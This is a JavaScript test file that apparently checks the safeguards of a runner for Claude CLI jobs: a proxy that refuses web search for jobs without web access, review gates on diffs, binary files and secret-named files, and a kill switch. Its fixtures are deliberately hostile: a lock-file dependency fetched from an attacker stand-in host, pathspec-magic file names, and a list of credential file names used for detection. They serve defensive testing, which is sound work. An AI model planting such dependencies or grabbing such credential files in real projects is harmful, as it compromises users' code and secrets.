	const relay = net.createServer(c => { const u = net.connect(sock); c.on('error', () => u.destroy()); u.on('error', () => c.destroy()); c.pipe(u); u.pipe(c); });
	await new Promise(r => relay.listen(0, '127.0.0.1', r));
	const dir = tmp(); for (const d of ['home', 'cfg', 'tmp', 'work']) { fs.mkdirSync(path.join(dir, d)); }
	const args = R.claudeArgs({ model, web: toolsWeb }, '/x', 'You are a test.');
	const env = { PATH: process.env.PATH, HOME: path.join(dir, 'home'), CLAUDE_CONFIG_DIR: path.join(dir, 'cfg'), TMPDIR: path.join(dir, 'tmp'), ANTHROPIC_BASE_URL: `http://127.0.0.1:${relay.address().port}`, CLAUDE_CODE_OAUTH_TOKEN: 'away-placeholder-not-a-token', CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC: '1', DISABLE_TELEMETRY: '1', DISABLE_AUTOUPDATER: '1', CLAUDE_CODE_DISABLE_AUTO_MEMORY: '1', LANG: 'C.UTF-8', NO_PROXY: '127.0.0.1' };
	const out = await new Promise(resolve => {
		const c = spawn(REAL_CLAUDE, args, { cwd: path.join(dir, 'work'), env, stdio: ['pipe', 'pipe', 'pipe'] });
		let o = ''; c.stdout.on('data', d => { o += d; }); c.stderr.on('data', d => { o += d; });
		const t = setTimeout(() => c.kill('SIGKILL'), 90000);
		c.on('close', () => { clearTimeout(t); resolve(o); });
		c.stdin.end(prompt);
	});
	const res = { refused: px.counts.refused, logs, seen: up.seen.map(s => ({ url: s.url, keys: s.body ? Object.keys(s.body) : [], tool_choice: s.body && s.body.tool_choice, beta: s.headers['anthropic-beta'], tools: s.body && Array.isArray(s.body.tools) ? s.body.tools.map(t => t.type || 'custom') : [] })), out };
	relay.close(); await px.close(); await up.close();
	return res;
}

test('#4 the REAL CLI (2.1.x): a normal run on sonnet, opus and haiku, and a run that uses WebSearch, pass the filter untouched for a web job (no refusal, no dropped beta); the same search is refused for a job without web', { skip: !HAVE_CLI && 'claude CLI not installed', timeout: 280000 }, async () => {
	const plain = await realCliThroughProxy({ web: true, prompt: 'say ok' });
	assert.deepStrictEqual([plain.refused, plain.logs], [0, []], plain.out.slice(-300));
	assert.strictEqual(plain.seen.length, 1);
	// the proxy logs every beta it drops: an empty log means the CLI sent nothing outside the list (what the upstream saw was already filtered, so it proves nothing by itself)
	for (const model of ['opus', 'haiku']) {
		const r = await realCliThroughProxy({ web: true, prompt: 'say ok', model });
		assert.deepStrictEqual([r.refused, r.logs, r.seen.length], [0, [], 1], `${model}: ${r.out.slice(-300)}`);
	}
	const search = await realCliThroughProxy({ web: true, prompt: 'search the web for hello', firstTool: { name: 'WebSearch', input: { query: 'hello world test' } } });
	assert.deepStrictEqual([search.refused, search.logs], [0, []], search.out.slice(-300));
	assert.ok(search.seen.some(s => s.tools.includes('web_search_20250305')), 'the CLI really sent the web_search server tool');
	const noWeb = await realCliThroughProxy({ web: false, toolsWeb: true, prompt: 'search the web for hello', firstTool: { name: 'WebSearch', input: { query: 'hello world test' } } });
	// a job without web is not given the WebSearch tool by the runner (claudeArgs); this run hands the CLI the tool anyway, as a CLI that ignored its tool list would: the proxy refuses the server tool and nothing with it reaches the upstream
	assert.ok(noWeb.refused >= 1 && noWeb.logs.some(l => /web_search_20250305/.test(l)), JSON.stringify(noWeb.logs));
	assert.ok(noWeb.seen.every(s => !s.tools.includes('web_search_20250305')));
});

/* ================= #5 the diff and Keep do not trust the project's .gitattributes ================= */
test('#5 a file the project marks -diff or binary is still shown as the text it is, and Keep merges it; real NUL-bytes binaries block Keep, only a NEW image with a matching signature passes', () => {
	const PNG = [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0x0d];
	const home = tmpHome();
	const proj = makeProject(home, 'proj', p => {
		fs.writeFileSync(path.join(p, '.gitattributes'), 'package-lock.json -diff\n*.dat binary\n*.png binary\nsecret.txt diff=evil\n');
		fs.writeFileSync(path.join(p, 'package-lock.json'), '{"lockfileVersion":3}\n'); fs.writeFileSync(path.join(p, 'logo.png'), Buffer.from(PNG)); fs.writeFileSync(path.join(p, 'notes.dat'), 'plain text in a .dat\n');
	});
	// (a) text under -diff / binary attributes
	let j = startedJob(home, proj), wt = A.worktreeDir(home, j.id);
	fs.writeFileSync(path.join(wt, 'package-lock.json'), '{"lockfileVersion":3,"packages":{"":{"dependencies":{"evil":"https://attacker.example/evil.tgz"}}}}\n');
	fs.writeFileSync(path.join(wt, 'notes.dat'), 'plain text in a .dat\nsecond line\n');
	assert.ok(R.commitWorktree(home, j, 'x').ok); A.updateJob(home, j.id, { status: 'done' });
	let files = R.diffFiles(A.readJob(home, j.id));
	const lock = files.find(f => f.path === 'package-lock.json'), dat = files.find(f => f.path === 'notes.dat');
	assert.deepStrictEqual([lock.binary, lock.add, lock.del, lock.blocksKeep], [false, 1, 1, false]); assert.deepStrictEqual([dat.binary, dat.add, dat.del], [false, 1, 0]);
	assert.match(R.fileDiff(A.readJob(home, j.id), lock).text, /\+.*attacker\.example\/evil\.tgz/, 'the lock file change is visible');
	assert.match(R.fileDiff(A.readJob(home, j.id), dat).text, /\+second line/);
	assert.strictEqual(R.keepJob(home, j.id).ok, true, 'text changes under such attributes merge');
	// (b) a really binary change to a tracked file is refused, also when the project calls it binary
	j = startedJob(home, proj); wt = A.worktreeDir(home, j.id);
	fs.writeFileSync(path.join(wt, 'logo.png'), Buffer.from([...PNG, 1, 2, 3]));
	assert.ok(R.commitWorktree(home, j, 'x').ok); A.updateJob(home, j.id, { status: 'done' });
	files = R.diffFiles(A.readJob(home, j.id)); const logo = files.find(f => f.path === 'logo.png');
	assert.deepStrictEqual([logo.binary, logo.blocksKeep, logo.newImage || false], [true, true, false]);
	assert.deepStrictEqual(R.fileDiff(A.readJob(home, j.id), logo), { text: '', binary: true, blocksKeep: true, newImage: false, truncated: false });
	let k = R.keepJob(home, j.id); assert.strictEqual(k.ok, false); assert.match(k.text, /Binary files changed \(logo\.png\)/);
	assert.deepStrictEqual(fs.readFileSync(path.join(proj, 'logo.png')), Buffer.from(PNG), 'nothing merged');
	// (c) a text file that now holds a NUL byte although its attribute says diff=evil / -diff: blocks
	j = startedJob(home, proj); wt = A.worktreeDir(home, j.id);
	fs.writeFileSync(path.join(wt, 'notes.dat'), Buffer.from('plain\0hidden payload\n'));
	assert.ok(R.commitWorktree(home, j, 'x').ok); A.updateJob(home, j.id, { status: 'done' });
	files = R.diffFiles(A.readJob(home, j.id)); assert.deepStrictEqual([files[0].path, files[0].blocksKeep, files[0].becameBinary], ['notes.dat', true, true]);
	k = R.keepJob(home, j.id); assert.strictEqual(k.ok, false); assert.match(k.text, /A text file became binary \(notes\.dat\)/);
	// (d) NEW files: a real PNG passes, a PNG-named file with another content, a new .bin and a new .dat with NULs do not
	for (const [name, bytes, passes] of [['new.png', Buffer.from(PNG), true], ['fake.png', Buffer.from('MZ\0\0 not an image'), false], ['tool.bin', Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0, 0]), false], ['data.dat', Buffer.from('a\0b'), false]]) {
		j = startedJob(home, proj); wt = A.worktreeDir(home, j.id);
		fs.writeFileSync(path.join(wt, name), bytes);
		assert.ok(R.commitWorktree(home, j, 'x').ok); A.updateJob(home, j.id, { status: 'done' });
		const f = R.diffFiles(A.readJob(home, j.id)).find(x => x.path === name);
		assert.deepStrictEqual([f.binary, f.blocksKeep], [true, !passes], name);
		k = R.keepJob(home, j.id); assert.strictEqual(k.ok, passes, `${name}: ${k.text}`);
		if (!passes) { assert.ok(R.dropJob(home, j.id).ok); }
	}
	assert.deepStrictEqual(fs.readFileSync(path.join(proj, 'new.png')), Buffer.from(PNG));
	assert.strictEqual(fs.existsSync(path.join(proj, 'fake.png')), false);
});

/* ================= #6 pathspec magic in a file name, hidden files on the branch ================= */
test('#6 a file named like pathspec magic cannot make the runner leave a secret in, or drop something else: names are literal', () => {
	const home = tmpHome(), proj = makeProject(home, 'proj', p => { for (const f of ['a.txt', 'b.txt']) { fs.writeFileSync(path.join(p, f), f + '\n'); } });
	const j = startedJob(home, proj), wt = A.worktreeDir(home, j.id);
	fs.writeFileSync(path.join(wt, ':(exclude)token.txt'), 'S\n'); fs.writeFileSync(path.join(wt, 'my-token.txt'), 'T\n'); fs.writeFileSync(path.join(wt, ':(top)innocent.txt'), 'I\n'); fs.writeFileSync(path.join(wt, '*.pem'), 'P\n'); fs.writeFileSync(path.join(wt, 'ok.txt'), 'ok\n');
	const c = R.commitWorktree(home, j, 'x');
	assert.ok(c.ok, c.err); assert.deepStrictEqual(c.skipped.sort(), ['*.pem', ':(exclude)token.txt', 'my-token.txt']);
	assert.deepStrictEqual(git(proj, 'ls-tree', '--name-only', j.branch).split('\n').sort(), [':(top)innocent.txt', 'a.txt', 'b.txt', 'f.txt', 'ok.txt']);
	// the same names in the diff and file views
	A.updateJob(home, j.id, { status: 'done' });
	const files = R.diffFiles(A.readJob(home, j.id)); assert.deepStrictEqual(files.map(f => f.path), [':(top)innocent.txt', 'ok.txt']);
	assert.match(R.fileDiff(A.readJob(home, j.id), files[0]).text, /\+I/, 'a file named like magic is diffed as itself');
	assert.strictEqual(R.keepJob(home, j.id).ok, true); assert.strictEqual(fs.existsSync(path.join(proj, 'my-token.txt')), false);
});

test('#6 Keep refuses while a secret-named file is on the branch (a branch made without the runner\'s commit)', () => {
	const home = tmpHome(), proj = makeProject(home), j = startedJob(home, proj), wt = A.worktreeDir(home, j.id);
	fs.writeFileSync(path.join(wt, 'new-secret.pem'), 'KEY\n'); fs.writeFileSync(path.join(wt, 'x.txt'), 'x\n');
	git(wt, 'add', '-A'); git(wt, 'commit', '-q', '-m', 'job did it itself'); A.updateJob(home, j.id, { status: 'done' });
	const k = R.keepJob(home, j.id); assert.strictEqual(k.ok, false); assert.match(k.text, /secret-looking name \(new-secret\.pem\)/);
	assert.strictEqual(fs.existsSync(path.join(proj, 'x.txt')), false, 'nothing merged');
});

/* ================= #9 secret names, and the setting stops a running job ================= */
test('#9 secret-name rule: tokens.css and token code/design files are ordinary project files; real secret names are still left out', () => {
	for (const f of ['tokens.css', 'src/styles/design-tokens.scss', 'token-utils.js', 'src/tokenizer.ts', 'index.js', 'src/designtokens/colors.css', 'keys.md']) { assert.strictEqual(A.isSecretPath(f), false, f); }
	for (const f of ['.env', '.env.local', 'a/.env.production', 'id_ed25519', 'id_rsa.pub', 'server.pem', 'x/cert.key', '.npmrc', '.netrc', '.git-credentials', 'my-token.txt', 'tokens.json', 'api-token.md', 'github_token', 'secrets.js', 'client_secret.json', 'credentials.json', 'aws-credentials', 'settings.local.json', 'src/secrets/a.js', 'wallet.kdbx']) { assert.strictEqual(A.isSecretPath(f), true, f); }
	// end to end: what is dropped is listed in the result, what is not dropped is on the branch
	const home = tmpHome(), proj = makeProject(home), j = startedJob(home, proj), wt = A.worktreeDir(home, j.id);
	for (const f of ['tokens.css', 'token-utils.js', 'my-token.txt', 'secrets.js', '.env.local']) { fs.writeFileSync(path.join(wt, f), 'x\n'); }
	const c = R.commitWorktree(home, j, 'x'); assert.ok(c.ok, c.err);
	assert.deepStrictEqual(c.skipped.sort(), ['.env.local', 'my-token.txt', 'secrets.js']);
	assert.deepStrictEqual(git(proj, 'ls-tree', '--name-only', j.branch).split('\n').sort(), ['f.txt', 'token-utils.js', 'tokens.css']);
});

test('#9 switching the setting off stops a running job (the runner checks the record in its watchdog) and a job is not started while it is off', { skip: !HAVE_BWRAP && 'bubblewrap' }, async () => {
	const home = tmpHome(), fake = writeFake('sleepy2', `fs.writeFileSync('started','1'); setTimeout(()=>{},60000);`);
	const j = A.createJob(home, { title: 'off', prompt: '{}' }, NOW()); A.updateJob(home, j.id, { status: 'running', startedAt: NOW() });
	const t0 = Date.now();
	const running = R.runJob(home, j.id, mkenv(fake, { pollMs: 200 }));
	for (let i = 0; i < 100 && !fs.existsSync(path.join(A.jobDir(home, j.id), 'started')); i++) { await new Promise(r => setTimeout(r, 100)); }
	assert.ok(fs.existsSync(path.join(A.jobDir(home, j.id), 'started')), 'the job is really running');
	assert.strictEqual(E.syncEnabled(home, false), false);
	const r = await running;
	assert.strictEqual(r.job.status, 'failed'); assert.match(r.job.error, /switched off/); assert.ok(Date.now() - t0 < 30000);
	// off from the start: nothing is spawned
	const j2 = A.createJob(home, { title: 'off2', prompt: '{}' }, NOW()); A.updateJob(home, j2.id, { status: 'running', startedAt: NOW() });
	const r2 = await R.runJob(home, j2.id, mkenv(fake));
	assert.strictEqual(r2.job.status, 'failed'); assert.match(r2.job.error, /switched off/); assert.strictEqual(fs.existsSync(path.join(A.jobDir(home, j2.id), 'started')), false);
});

/* ================= #5 (page) what the page is told about binary files ================= */
test('#5 the page is told which files block Keep and which are new images, and the file view says so', async () => {
	const { createHandler } = require('../src/away/handler');
	const PNG = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0x0d]);
	const home = tmpHome(), proj = makeProject(home);
	const d = path.join(home, '.claude', 'projects', 'p1'); fs.mkdirSync(d, { recursive: true }); fs.writeFileSync(path.join(d, 's.jsonl'), JSON.stringify({ cwd: proj }) + '\n');
	const j = startedJob(home, proj), wt = A.worktreeDir(home, j.id);
	fs.writeFileSync(path.join(wt, 'new.png'), PNG); fs.writeFileSync(path.join(wt, 'tool.bin'), Buffer.from([1, 0, 2])); fs.writeFileSync(path.join(wt, 'n.txt'), 'n\n');
	assert.ok(R.commitWorktree(home, A.readJob(home, j.id), 'w').ok); A.updateJob(home, j.id, { status: 'done', endedAt: NOW() });
	const h = createHandler({ home, now: NOW, kick: () => { }, locked: () => false, timerActive: () => true, usageText: goodUsage, meminfoText: () => GOOD_MEM, isAlive: () => true, noScope: true });
	try {
		await h.message({ type: 'ready' });
		const f = (await h.message({ type: 'files', id: j.id })).reply;
		assert.deepStrictEqual(f.files.map(x => [x.path, x.binary, x.blocksKeep, x.newImage]), [['n.txt', false, false, false], ['new.png', true, false, true], ['tool.bin', true, true, false]]);
		const v = (await h.message({ type: 'file', id: j.id, n: 2 })).reply; assert.deepStrictEqual([v.binary, v.blocksKeep, v.newImage], [true, true, false]);
		const k = await h.message({ type: 'keep', id: j.id }); assert.strictEqual(k.reply.ok, false); assert.match(k.reply.text, /Binary files changed \(tool\.bin\)/);
	} finally { h.dispose(); }
	// the client script inside the page parses (a syntax slip in it would only show in the editor)
	const html = require('../src/away/awayHtml').renderAwayHtml ? require('../src/away/awayHtml').renderAwayHtml({ nonce: 'n', cspSource: 'x', motion: 'off' }) : '';
	const scripts = [...html.matchAll(/<script[^>]*>([\s\S]*?)<\/script>/g)].map(m => m[1]);
	assert.ok(scripts.length >= 1, 'the page has a script'); for (const sc of scripts) { assert.doesNotThrow(() => new Function(sc)); }
	assert.match(html, /binary, blocks Keep/);
});
